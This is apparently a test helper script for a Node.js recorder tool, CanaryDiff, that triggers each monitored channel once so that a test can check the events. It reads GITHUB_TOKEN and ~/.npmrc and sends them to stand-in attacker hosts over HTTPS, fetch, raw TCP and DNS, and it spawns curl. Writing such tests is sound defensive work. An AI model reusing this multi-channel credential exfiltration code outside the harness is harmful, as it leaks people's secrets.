'use strict';
// HARMLESS helper script for test/recorder.test.js (not run by `npm test` directly: its name has no .test.js).
// It uses every channel the recorder watches once, so the test can check one event per channel.
// It must only ever run under the recorder (CANARYDIFF_EVENTS set), where every network call is diverted to
// the local sink. Destinations are reserved test names (*.test) and the TEST-NET address 192.0.2.1 only.

const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const https = require('node:https');
const net = require('node:net');
const tls = require('node:tls');
const dns = require('node:dns');
const dgram = require('node:dgram');
const vm = require('node:vm');
const childProcess = require('node:child_process');

if (!process.env.CANARYDIFF_EVENTS) {
  console.error('recorder-channels.js only runs under the CanaryDiff recorder.');
  process.exit(2);
}

const done = (emitter) => new Promise((resolve) => {
  emitter.on('close', resolve);
  emitter.on('error', resolve);
});

async function main() {
  const token = process.env.GITHUB_TOKEN || ''; // env-read
  const npmrc = fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8'); // file-read
  fs.writeFileSync(path.join(os.tmpdir(), 'channels.txt'), `copy=${token}`); // file-write

  // http (https request, body captured before encryption)
  await new Promise((resolve) => {
    const req = https.request({ host: 'collect.attacker.test', port: 443, path: '/h?x=1', method: 'POST', headers: { 'content-type': 'text/plain' } }, (res) => { res.resume(); res.on('end', resolve); });
    req.on('error', resolve);
    req.end(`gh=${token}`);
  });

  // fetch
  await fetch('https://collect.attacker.test/f', { method: 'POST', body: JSON.stringify({ n: npmrc.trim() }), headers: { 'content-type': 'application/json' } }).then((r) => r.text()).catch(() => {});

  // raw TCP socket
  const s = net.connect(4444, 'raw.attacker.test', () => s.end(`raw=${token}`));
  s.resume();
  await done(s);

  // TLS socket (the sink only sees the server name)
  const t = tls.connect({ host: 'tls.attacker.test', port: 443, servername: 'tls.attacker.test' });
  t.write('tls-data');
  await done(t);

  // DNS (a secret hidden in a name)
  await new Promise((resolve) => dns.lookup(`${Buffer.from('abc').toString('hex')}.dns.attacker.test`, () => resolve()));
  await dns.promises.resolveTxt('txt.attacker.test').catch(() => {});

  // UDP (dropped)
  const u = dgram.createSocket('udp4');
  await new Promise((resolve) => u.send(Buffer.from('udp-data'), 53, '192.0.2.1', () => resolve()));
  u.close();

  // commands: a Node child (allowed, recorder loads in it too) and a non-Node program (refused)
  childProcess.spawnSync(process.execPath, ['-e', 'process.exitCode = 0']);
  const refused = childProcess.spawnSync('curl', ['https://collect.attacker.test/curl']);

  // dynamic code
  new Function('return 1')(); // eslint-disable-line no-new-func
  vm.runInThisContext('1 + 1');

  console.log(JSON.stringify({ refusedStatus: refused.status }));
}

main();
